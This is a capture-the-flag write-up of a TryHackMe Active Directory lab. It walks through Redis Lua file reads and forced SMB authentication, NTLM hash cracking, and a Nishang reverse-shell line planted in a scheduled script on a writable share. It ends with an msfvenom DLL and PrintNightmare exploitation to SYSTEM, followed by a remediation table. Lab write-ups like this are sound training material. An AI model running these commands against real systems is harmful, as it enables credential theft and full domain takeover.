# TryHackMe — VulnNet: Active

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Windows Server 2019 (Active Directory Domain Controller)
**Domain:** `vulnnet.local`
**Skills:** Redis enumeration, Lua `dofile` sandbox abuse for arbitrary file read, forced SMB authentication (NTLM capture via Responder), offline hash cracking, SMB share script hijacking, Nishang reverse shell staging, PrintNightmare (CVE-2021-1675) remote exploitation

> This writeup redacts credentials and flag values, keeping the method visible without handing over the room's answers directly.

## Summary

VulnNet: Active is a medium-rated Active Directory room centered on an exposed, outdated Redis instance running directly on the Domain Controller. Redis's Lua scripting engine is abused twice: first to read `user.txt` directly off the filesystem via `dofile`, and second to force the server to make an outbound SMB connection to an attacker-controlled listener, leaking the connecting account's NTLM hash to Responder. Cracking that hash grants SMB access to a writable share, where a scheduled/monitored PowerShell script is hijacked to deliver a reverse shell. The resulting foothold is vulnerable to PrintNightmare, exploited remotely to gain a SYSTEM shell on the Domain Controller.

## Enumeration

### Nmap

```
53/tcp    open  domain        Simple DNS Plus
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
6379/tcp  open  redis         Redis key-value store 2.8.2402
9389/tcp  open  mc-nmf        (.NET Message Framing / AD Web Services)
```

`rpcclient` and `smbclient` both returned access denied for anonymous/null session attempts. The standout service was **Redis 2.8.2402** — a very old, unauthenticated version running directly on what later proved to be the Domain Controller itself.

### Redis Enumeration

```bash
redis-cli -h 10.10.84.7
> INFO
> CONFIG GET *
```

The configuration dump leaked a Windows username relevant to the box:

```
enterprise-security
```

## Initial Access

### Redis Lua `dofile` Abuse — Arbitrary File Read

Older, unauthenticated Redis instances allow executing Lua scripts via `EVAL`, and Lua's `dofile` function can be abused to read arbitrary files from the host filesystem (since `EVAL` scripts run with the same filesystem access as the Redis server process itself):

```lua
eval "dofile('C:\\\\Users\\\\enterprise-security\\\\Desktop\\\\user.txt')" 0
```

This retrieved `user.txt` directly, without needing a shell at all.

### Forcing an Outbound SMB Connection — NTLM Hash Capture

The same `dofile` primitive was used again, but this time pointed at a **UNC path** rather than a local file — causing the Redis server process to attempt to connect to (and authenticate against) an attacker-controlled SMB listener:

```bash
responder -I tun0 -dvw
```

```lua
eval "dofile('//10.8.179.136/share')" 0
```

The share name itself doesn't need to exist; Windows will still attempt NTLM authentication against it as part of resolving the UNC path. Responder captured the resulting NTLMv2 hash for the account the Redis service was running as (`enterprise-security`).

### Cracking the Hash

```bash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

This recovered the plaintext password:

```
enterprise-security : [REDACTED]
```

### SMB Access and Foothold

```bash
smbclient -L //10.10.84.7 -U enterprise-security --password '[REDACTED]'
```

A share, **`Enterprise-Share`**, was both readable and **writable**:

```bash
smbclient //10.10.84.7/Enterprise-Share -U enterprise-security --password '[REDACTED]'
```

Inside, a PowerShell script, `PurgeIrrelevantData_1826.ps1`, was downloaded (`mget`). Its naming and location strongly suggested it was executed automatically/periodically (e.g. via a scheduled task) under some other, potentially more privileged context.

### Weaponizing the Script

The file's contents were replaced with a **Nishang** reverse shell payload (`Invoke-PowerShellTcp.ps1`), with the following line appended to actually trigger the connection on execution:

```powershell
Invoke-PowerShellTcp -Reverse -IPAddress 10.8.179.136 -Port 9001
```

The modified script was uploaded back to the share (overwriting the original), and a listener was started:

```bash
rlwrap nc -nlvp 9001
```

Once whatever process/schedule runs that script executed next, a reverse shell was returned as **`enterprise-security`**.

## Privilege Escalation

Checking privileges:

```cmd
whoami /all
```

revealed **`SeImpersonatePrivilege`** was enabled — a known local privilege escalation vector (exploitable via "Potato"-family tools). However, since this host is a Domain Controller, the **PrintNightmare** vulnerability (CVE-2021-1675) was checked and exploited instead, as it allows remote exploitation over SMB/RPC directly against the Print Spooler service.

### Preparing the Exploit Environment

A Python virtual environment was set up to run `cube0x0`'s modified Impacket fork (required for the PrintNightmare exploit's RPC bindings):

```bash
apt install virtualenv
git clone https://github.com/cube0x0/impacket.git
cd impacket
virtualenv --python=python3 impacket
source impacket/bin/activate
pip3 install .
```

A malicious DLL payload was generated:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker-ip> LPORT=1337 -f dll > shell.dll
```

A Metasploit handler was started to catch the callback:

```
use multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <attacker-ip>
set LPORT 1337
run
```

An SMB server was stood up (inside the virtual environment) to host the malicious DLL, since the exploit needs to reference it via UNC path:

```bash
smbserver.py share `pwd` -smb2support
```

### Exploitation — CVE-2021-1675 (PrintNightmare)

Using the previously recovered domain credentials, the PrintNightmare exploit (`cube0x0`'s `CVE-2021-1675.py`) was run against the Domain Controller, pointing it at the hosted malicious DLL:

```bash
python3 CVE-2021-1675.py VULNNET/enterprise-security:'[REDACTED]'@vulnnet.local '\\10.8.179.136\share\shell.dll'
```

This abused a flaw in the Print Spooler's RPC interface (`RpcAddPrinterDriverEx`) that fails to properly enforce privilege checks on driver installation, allowing the specified DLL to be loaded and executed with **SYSTEM** privileges on the Domain Controller.

After a short wait, a Meterpreter session was returned on the earlier `multi/handler` listener, running as SYSTEM. `system.txt` was retrieved from the Administrator's desktop, confirming full domain compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Unauthenticated, outdated Redis instance | Redis 2.8.x (ancient, long out of support) was reachable with no authentication, directly on a Domain Controller | Never run Redis (or any data store) on a Domain Controller; require authentication (`requirepass`/ACLs) for all Redis instances; restrict network access to trusted hosts only |
| Lua `dofile` arbitrary file read / forced authentication | Redis's scripting engine allowed both local file disclosure and forced outbound SMB connections via `dofile` | Disable Lua scripting if not required, or strictly sandbox/patch to a modern Redis version; block outbound SMB to untrusted networks at the host/network firewall level |
| Weak, crackable service account password | `enterprise-security`'s NTLM hash was crackable against a common wordlist | Enforce strong, randomly generated passwords, especially for service accounts |
| Writable SMB share containing an auto-executed script | A share allowed any authenticated user to overwrite a script that was later executed automatically, under a different (and ultimately privileged-adjacent) context | Apply least-privilege ACLs on shares, especially ones backing automated/scheduled processes; never allow write access to scripts that run outside the writer's own context |
| CVE-2021-1675 (PrintNightmare) | Unpatched Print Spooler service vulnerable to a flaw in privileged driver installation RPC calls | Apply Microsoft's PrintNightmare security updates immediately on all systems, especially Domain Controllers; disable the Print Spooler service entirely on DCs, which rarely need it |

## Tools Used

- `nmap` — port/service scanning
- `redis-cli` — Redis enumeration and Lua-based exploitation
- Responder — NTLM hash capture via forced SMB authentication
- Hashcat — offline hash cracking
- `smbclient` — SMB share enumeration, download, and script upload
- Nishang (`Invoke-PowerShellTcp.ps1`) — reverse shell payload
- `netcat` — reverse shell listeners
- `msfvenom` / Metasploit (`multi/handler`) — DLL payload generation and handling
- Impacket (`cube0x0` fork) + `smbserver.py` — PrintNightmare exploitation infrastructure
- CVE-2021-1675 PoC (`cube0x0`) — PrintNightmare remote exploitation
